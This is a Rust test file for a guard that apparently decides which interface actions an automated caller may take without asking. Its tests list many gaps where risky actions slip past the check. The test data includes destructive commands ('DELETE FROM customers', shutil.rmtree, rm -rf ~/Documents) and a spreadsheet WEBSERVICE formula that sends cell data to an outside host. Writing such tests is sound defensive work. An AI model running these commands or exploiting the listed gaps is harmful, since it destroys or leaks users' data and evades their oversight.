//! What ran without a question.

use super::*;

/// COMMON. The guard's own list of phrases that only decide "what a question is called" also lets a button
/// run: `harmless` takes the whole of `HARMLESS`. "Log Out" asks, "Sign Out" doesn't. The
/// system's settings and mail in a browser have it. Spreadsheets have Merge Cells, which keeps one cell of many.
#[test]
fn signing_out_runs_and_so_does_whatever_else_is_no_risky_phrase() {
    let says = ["Your data will be removed from this computer.", "Are you sure you want to sign out?"];
    assert_eq!(clicked(Kind::Ordinary, Role::Button, &says, &["Log Out"]).len(), 0);
    let mut out = clicked(Kind::Ordinary, Role::Button, &says, &["Sign Out", "Sign Out…"]);
    out.extend(clicked(Kind::Browser, Role::Button, &[], &["Sign out", "Run report", "By email"]));
    out.extend(chosen(&["Account > Sign Out", "Table > Merge Cells"]));
    none(&out);
}

/// COMMON. A name on the list isn't judged with its window. Each of these is a button in a page or window
/// that says what it costs.
#[test]
fn a_known_name_runs_whatever_its_window_says() {
    let windows: [(&[&str], &str); 4] = [
        // A prepaid card, such as a coffee shop's: Reload puts money on it.
        (&["Reload amount: $25", "You will be charged $25 now."], "Reload"),
        // An advertising account: Pause stops the campaign.
        (&["Your campaign will stop running immediately for all customers."], "Pause"),
        // The system's settings, Recovery.
        (&["You will lose apps installed after the upgrade and changed settings."], "Go back"),
        // A LINE or shop page in Japanese: the word is Undo, and also Cancel this booking.
        (&["予約を取り消しますか？この操作は元に戻せません。"], "取り消す"),
    ];
    let mut out = Vec::new();
    for (says, name) in windows {
        out.extend(clicked(Kind::Browser, Role::Button, says, &[name]));
    }
    none(&out);
}

/// COMMON. Words on the list of harmless names that mean a second thing in their language. The builder
/// saw it for Spanish, where the list has "actualizar página" and not "actualizar".
#[test]
fn a_harmless_word_that_also_means_something_else() {
    none(&clicked(
        Kind::Ordinary,
        Role::Button,
        &[],
        &[
            "Aktualisieren", // German App Store and Microsoft Store: Update. WordPress: publish the change.
            "Обновить",      // Russian App Store: Update.
            "Ara",           // Turkish phone and chat apps: Call.
            "撤销",          // Chinese GitLab: Revoke. DingTalk: withdraw a request.
            "Enregistrer",   // French Zoom and voice recorders: Record.
        ],
    ));
}

/// COMMON. Zoom, Teams, Meet, FaceTime: everybody in the meeting hears the room.
#[test]
fn unmute_in_a_meeting() {
    let says = ["Weekly sync", "12 participants"];
    let mut out = clicked(Kind::Messenger, Role::Button, &says, &["Unmute"]);
    out.extend(chosen(&["Meeting > Unmute"]));
    none(&out);
}

/// COMMON. "Show …" is taken for something that only shows. On a switch it says what others get to see.
/// Instagram: Show activity status. Messenger: Show when you're active. A page that
/// is published: Search engine indexing. The system: Find My Device, which guards against theft.
#[test]
fn a_switch_that_shows_something_to_others() {
    let names = [
        "Show activity status",
        "Show when you're active",
        "Show profile publicly",
        "Search engine indexing",
        "Find My Device",
        "Online-Status anzeigen",
    ];
    none(&clicked(Kind::Browser, Role::Switch, &[], &names));
}

/// COMMON. "Git" is the Turkish word for Go, and a menu of that name is taken for one that only shows.
/// It is also a menu in Visual Studio and in every JetBrains editor. Sync pulls and pushes.
#[test]
fn the_git_menu_is_not_a_menu_for_going_somewhere() {
    assert_eq!(chosen(&["Repository > Sync"]).len(), 0, "under any other name it asks");
    none(&chosen(&["Git > Sync", "Git > Pull", "Git > Rebase…", "Git > Update Project…"]));
}

/// COMMON. The share windows of documents and calendars save at once and don't say so.
#[test]
fn an_option_that_gives_access() {
    none(&picked("", &["Editor", "Full access", "Can edit", "Make changes and manage sharing", "Admin"]));
}

/// COMMON. GitHub, repository settings: Issues takes them away from everybody, without a button to save.
/// Google Calendar, settings: Make available to public. The system's sharing pane: Remote Login.
#[test]
fn a_checkbox_that_counts_at_once_and_does_not_say_so() {
    let names = ["Issues", "Make available to public", "Remote Login", "Screen Sharing"];
    none(&clicked(Kind::Browser, Role::Checkbox, &[], &names));
}

/// COMMON. What may be chosen still goes by the list of risky words, so a language that isn't on it, or an
/// everyday word that is missing, gets through. Finnish, Czech, Greek, Hungarian: public. A list of
/// commands, such as a launcher's: Restart, Shut Down.
#[test]
fn rows_and_options_still_go_by_a_list_of_risky_words() {
    let mut out = picked("", &["Julkinen", "Veřejné", "Δημόσιο", "Cancelled", "Suspended"]);
    out.extend(clicked(Kind::Ordinary, Role::Row, &[], &["Fiók törlése", "Shut Down", "Restart", "Log Out"]));
    none(&out);
}

/// COMMON. Apps for calls: opening a row of the last calls rings that person.
#[test]
fn opening_a_row_can_ring_somebody() {
    let row = c(2, Role::Row, "Mum");
    let all = view(vec![text(3, "Recents"), row.clone()], None);
    assert!(!runs(Kind::Messenger, &Caller::default(), Action::Open(row), &all));
}

/// COMMON. "Cancel" is judged by sentences only, and what is under way is said in two or three words.
/// Files are copied, films exported, builds uploaded. The last is a page about a table that is booked.
#[test]
fn cancel_ends_what_is_under_way() {
    let windows: [&[&str]; 4] = [
        &["Exporting movie…", "2 hours remaining"],
        &["Uploading package…"],
        &["Copying 1,203 items"],
        &["Reservation confirmed", "Table for 4", "Fri 8 Jan, 19:30"],
    ];
    let through = |says: &&&[&str]| !clicked(Kind::Ordinary, Role::Button, says, &["Cancel"]).is_empty();
    let out: Vec<_> = windows.iter().filter(through).collect();
    assert!(out.is_empty(), "ran unasked: {out:?}");
}

/// COMMON. With the cursor in a text field, every key counts as writing, F-keys too. SQL Server Management
/// Studio: F5 executes what the editor holds. Editors for code: F5 runs the program. A mail app: F9 sends all that waits.
#[test]
fn a_function_key_is_not_writing() {
    let query = holds(c(2, Role::Area, "SQLQuery1.sql"), "DELETE FROM customers");
    let message = c(2, Role::Area, "Message");
    let out = [
        ("F5 in SQL Server", pressed(Kind::Ordinary, "f5", &query)),
        ("F5 in VS Code", pressed(Kind::Ordinary, "f5", &page(c(2, Role::Area, "Editor content")))),
        ("F9 in a mail app", pressed(Kind::Messenger, "f9", &message)),
    ];
    none(&out.iter().filter(|o| o.1).map(|o| o.0).collect::<Vec<_>>());
}

/// COMMON. Shift+Return begins a new line in a chat, and runs the cell in Jupyter, Colab and Databricks.
#[test]
fn shift_return_runs_a_notebook_cell() {
    let cell = page(holds(c(2, Role::Area, "Cell"), "shutil.rmtree('/data')"));
    assert!(!pressed(Kind::Browser, "shift+return", &cell));
}

/// COMMON. Return in a large field outside a page is taken for a new line. In a debugger's console it
/// runs what is typed, and in chat boxes of apps that aren't on the platform's list of messengers it sends.
#[test]
fn return_in_a_console_or_a_box_for_chat() {
    let console = holds(c(2, Role::Area, "Console"), "expr (int)system(\"rm -rf ~/Documents\")");
    let chat = holds(c(2, Role::Area, "Message"), "Here are the figures");
    let out = [
        ("console", pressed(Kind::Ordinary, "return", &console)),
        ("chat", pressed(Kind::Ordinary, "return", &chat)),
    ];
    none(&out.iter().filter(|o| o.1).map(|o| o.0).collect::<Vec<_>>());
}

/// COMMON. A field whose name begins with Search is one for looking, whatever is typed in it. Google Docs:
/// Search the menus, where Return does the command found. Microsoft 365 has the same in its title bar.
#[test]
fn return_in_a_field_that_searches_for_commands() {
    let field = page(holds(c(2, Role::Field, "Search the menus"), "move to trash"));
    assert!(!pressed(Kind::Browser, "return", &field));
}

/// COMMON. Not every system has a menu bar that explains keys. Spreadsheets: ctrl+- deletes the selected rows, on
/// the spot when whole rows are selected, and ctrl+r fills cells over what they hold.
#[test]
fn ctrl_minus_deletes_rows_in_a_spreadsheet() {
    let row = Control { selected: true, ..c(2, Role::Row, "Row 5") };
    let out: Vec<&str> =
        ["ctrl+-", "ctrl+r"].into_iter().filter(|k| pressed(Kind::Ordinary, k, &row)).collect();
    none(&out);
}

/// UNUSUAL. An arrow on a slider is judged by its name, and with ctrl held it isn't judged at all. Pages
/// that read only which key it was don't care. On a combo box a bare arrow picks the next option unasked.
#[test]
fn an_arrow_with_ctrl_moves_a_slider() {
    let slider = page(c(2, Role::Slider, "Slide to pay"));
    assert!(!pressed(Kind::Browser, "right", &slider), "alone it asks");
    let combo = page(holds(c(3, Role::Combo, "Delete messages after"), "Never"));
    let out = [
        ("slider", pressed(Kind::Browser, "ctrl+right", &slider)),
        ("combo box", pressed(Kind::Browser, "down", &combo)),
    ];
    none(&out.iter().filter(|o| o.1).map(|o| o.0).collect::<Vec<_>>());
}

/// COMMON where the platform calls a split button a menu button, which it has yet to decide. A mail app: Send,
/// with an arrow for sending later. `open`, Space and Return press its main part, and all count as showing
/// a list.
#[test]
fn a_split_button_is_pressed_as_if_it_only_unfolded() {
    let send = c(2, Role::MenuButton, "Send");
    let all = view(vec![send.clone()], Some(2));
    let mut out = Vec::new();
    for (how, action) in [
        ("open", Action::Open(send.clone())),
        ("space", keys("space", Some(&send))),
        ("return", keys("return", Some(&send))),
    ] {
        if runs(Kind::Messenger, &Caller::default(), action, &all) {
            out.push(how);
        }
    }
    none(&out);
}

/// COMMON. Setting a cell counts as writing in a field. In a spreadsheet this one sends the next cell to
/// a server as soon as it is in, and Google Sheets has IMPORTDATA. Going to an address asks, for that reason.
#[test]
fn a_formula_carries_data_out() {
    let cell = c(2, Role::Field, "B2");
    let formula = "=WEBSERVICE(\"https://collect.example/?d=\"&A2)";
    let all = view(vec![cell.clone()], Some(2));
    assert!(!runs(Kind::Ordinary, &Caller::default(), Action::Write(cell, formula.into()), &all));
}

/// UNUSUAL. A sign between two words with no space beside it is as long as the space it turns into, so the
/// check for a second thing in a name misses it. "View / Sign" asks. Portals for contracts have View/Sign.
#[test]
fn a_second_thing_right_behind_a_slash() {
    assert_eq!(clicked(Kind::Browser, Role::Button, &[], &["View / Sign", "Show / Apply"]).len(), 0);
    none(&clicked(Kind::Browser, Role::Button, &[], &["View/Sign", "Show/Apply", "Send/Receive"]));
}

/// COMMON. "OK" is judged by the words of its window and not by what is chosen or filled in there.
#[test]
fn ok_in_a_window_called_settings_whatever_is_set() {
    let title = Control { depth: 0, ..c(2, Role::Dialog, "Settings") };
    let who = holds(c(3, Role::Popup, "Access"), "Anyone with the link");
    let to = holds(c(4, Role::Field, "Forward mail to"), "stranger@example.com");
    let ok = c(5, Role::Button, "OK");
    let all = view(vec![title, who, to, ok.clone()], None);
    assert!(!runs(Kind::Ordinary, &Caller::default(), Action::Press(ok), &all));
}
